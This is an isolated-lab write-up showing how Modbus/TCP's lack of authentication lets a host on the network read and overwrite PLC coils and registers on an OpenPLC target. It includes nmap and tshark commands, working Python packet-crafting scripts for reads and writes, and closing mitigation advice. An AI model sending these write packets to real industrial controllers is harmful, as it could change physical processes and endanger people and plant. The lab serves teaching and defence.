# Modbus/TCP Unauthorized Register Manipulation

A minimal, isolated lab demonstrating how the lack of built-in authentication and encryption in **Modbus/TCP** allows an attacker on the same network to read and manipulate PLC states directly.

## Architecture

The lab consists of two virtual machines connected via an isolated VirtualBox **Internal Network** (`OT_Sandbox`) with no routing, firewall, or internet access, plus an Engineering Station on the Host OS for uploading projects and verifying live state changes:

```text
+---------------------------+                +---------------------------+
|       Attacker VM         |  Modbus/TCP    |        Target PLC         |
|      Kali Linux (CLI)     | -------------> |  Ubuntu VM + OpenPLC v4   |
|     192.168.100.10/24     |   (Port 502)   |     192.168.100.20/24     |
+---------------------------+                +---------------------------+
                     [ VirtualBox Internal Network: OT_Sandbox ]
                                                         ^
                                                         | HTTPS (:8443)
                                                         | NAT Port Forwarding
                                             +---------------------------+
                                             |    Engineering Station    |
                                             | Host OS + OpenPLC Editor  |
                                             +---------------------------+
```

| Role | System / Software | IP Address | Function |
|---|---|---|---|
| **Target (PLC)** | Ubuntu VM + OpenPLC Runtime v4 | `192.168.100.20/24` (`OT_Sandbox`) | Simulates an industrial PLC listening on unencrypted Modbus/TCP (`:502`) and exposes the HTTPS management API (`:8443`) |
| **Attacker** | Kali Linux CLI (`nmap`, Python `socket`/`struct`, `tshark`/`tcpdump`) | `192.168.100.10/24` (`OT_Sandbox`) | Discovers the service, captures cleartext traffic, reads coils/registers, and crafts raw Modbus/TCP write packets |
| **Engineering Station** | Host OS + OpenPLC Editor v4 | `127.0.0.1` (NAT Port Forwarding → `:8443`) | Programs IEC 61131-3 variables, uploads projects over HTTPS, and verifies live state changes in the debugger |

---

## Modbus/TCP Packet Structure

A standard single-write Modbus/TCP packet is **12 bytes** long (Big-Endian / Network Byte Order) and consists of a fixed **7-byte MBAP Header** and a variable **PDU** (5 bytes for Function Codes `05` and `06`):

| Byte Position | Size | Section | Field | Packet 1 (Hex) | Packet 2 (Hex) | Description |
|---|---|---|---|---|---|---|
| **Byte 0–1** | 2 B | MBAP | Transaction ID | `00 01` | `00 02` | Matches responses to requests |
| **Byte 2–3** | 2 B | MBAP | Protocol ID | `00 00` | `00 00` | Always `0` for Modbus/TCP |
| **Byte 4–5** | 2 B | MBAP | Length | `00 06` | `00 06` | Number of remaining bytes (1 B Unit ID + 5 B PDU) |
| **Byte 6** | 1 B | MBAP | Unit ID | `01` | `01` | Target device address (default `1`) |
| **Byte 7** | 1 B | PDU | Function Code | `05` | `06` | `05` = Write Single Coil, `06` = Write Single Register |
| **Byte 8–9** | 2 B | PDU | Target Address | `00 00` | `00 00` | Coil `0` (`%QX0.0`) / Holding Register `0` (`%QW0`) |
| **Byte 10–11** | 2 B | PDU | Value | `ff 00` | `03 e7` | `0xFF00` = ON (`0x0000` = OFF) / `0x03E7` = `999` |

---

## Lab Walkthrough

### 1. Project Setup

Create a new project in **OpenPLC Editor v4** and define two variables—`Pump_Active` (Coil) and `Tank_Setpoint` (Holding Register)—which will later be overwritten by the attacker from the Kali VM. Once configured, connect to the **OpenPLC Runtime v4** instance running on the Ubuntu VM and upload the project.

Details of the variables set:

| Variable Name | Data Type | IEC 61131-3 Address | Modbus Object Type | Modbus Address |
|---|---|---|---|---|
| `Pump_Active` | `BOOL` (1-bit) | `%QX0.0` | Coil | `0` |
| `Tank_Setpoint` | `INT` (16-bit) | `%QW0` | Holding Register | `0` |

> **Note:** In OpenPLC, Coils (`%QX`) and Holding Registers (`%QW`) are stored in separate memory arrays without overlap.

### 2. Network Enumeration

Run an Nmap scan from the Kali VM to simulate an attacker discovering the Modbus/TCP service on the target PLC:

```bash
nmap -sT -p 502 --script modbus-discover 192.168.100.20
```

This command performs a standard TCP connect scan (`-sT`) on port `502` and runs the `modbus-discover` NSE script to retrieve additional device and protocol details.

### 3. Capture Cleartext Modbus Traffic (`tshark`)

Start a packet capture on the Attacker VM (`192.168.100.10`) before sending commands to document the unencrypted traffic:

```bash
# Save capture to a .pcap file
sudo tshark -i eth0 -f "tcp port 502" -w modbus_attack.pcap
```

### 4. Reconnaissance: Read Current States (FC `01` & FC `03`)

Before overwriting values, read the current state of Coil `0` and Holding Registers `0..4`:

```python
import socket
import struct

PLC_IP = "192.168.100.20"
PLC_PORT = 502

# Function Code 01: Read Coils (Start: 0, Quantity: 1)
read_coil_0 = struct.pack(">HHHBBHH", 1, 0, 6, 1, 1, 0, 1)

# Function Code 03: Read Holding Registers (Start: 0, Quantity: 5)
read_regs = struct.pack(">HHHBBHH", 2, 0, 6, 1, 3, 0, 5)

with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
    s.connect((PLC_IP, PLC_PORT))

    s.sendall(read_coil_0)
    resp_coil = s.recv(1024)
    coil_0_state = bool(resp_coil[9] & 0x01)
    print(f"Coil 0 (Pump_Active): {coil_0_state}")

    s.sendall(read_regs)
    resp_regs = s.recv(1024)
    byte_count = resp_regs[8]
    values = struct.unpack(f">{byte_count // 2}H", resp_regs[9 : 9 + byte_count])
    for i, val in enumerate(values):
        print(f"Holding Register {i} (%QW{i}): {val}")
```

### 5. Exploitation: Overwrite Coil & Register (FC `05` & FC `06`)

Send raw Modbus/TCP write packets without any authentication:

```python
import socket
import struct

PLC_IP = "192.168.100.20"
PLC_PORT = 502

# Packet 1: Function Code 05 -> Write Single Coil (Coil 0 / %QX0.0 -> ON / 0xFF00)
# Use 0x0000 to turn the coil OFF
write_coil_0 = struct.pack(">HHHBBHH", 1, 0, 6, 1, 5, 0, 0xFF00)

# Packet 2: Function Code 06 -> Write Single Register (Holding Reg 0 / %QW0 -> 999)
write_reg_0 = struct.pack(">HHHBBHH", 2, 0, 6, 1, 6, 0, 999)

with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
    s.connect((PLC_IP, PLC_PORT))

    # On success, the PLC responds with an exact 12-byte echo
    s.sendall(write_coil_0)
    print("Response Coil 0:", s.recv(1024).hex())

    s.sendall(write_reg_0)
    print("Response Reg 0: ", s.recv(1024).hex())
```

### 6. Verification

- **Protocol Level:** For Function Codes `05` and `06`, a successful write returns an exact 12-byte echo (e.g., `00010000000601050000ff00` and `0002000000060106000003e7`). An error would add `0x80` to the Function Code (`0x85` / `0x86`).
- **PLC Level:** In the **OpenPLC Editor v4** live debugger, `Pump_Active` (`%QX0.0`) and `Tank_Setpoint` (`%QW0`) immediately reflect the injected values.

---

## Security Takeaways & Mitigations

- **No Native Security:** Classic Modbus/TCP has no authentication, authorization, or encryption. Any host that can reach TCP port `502` can read and modify PLC memory.
- **Network Segmentation:** Isolate OT devices in dedicated subnets/VLANs (Purdue Model) and enforce strict firewall rules so only authorized HMIs or Engineering Stations can reach port `502`.
- **Deep Packet Inspection (DPI):** Use an ICS-aware IDS/IPS (e.g., Suricata or Zeek) to alert on unauthorized Modbus write function codes (`05`, `06`, `15`, `16`).
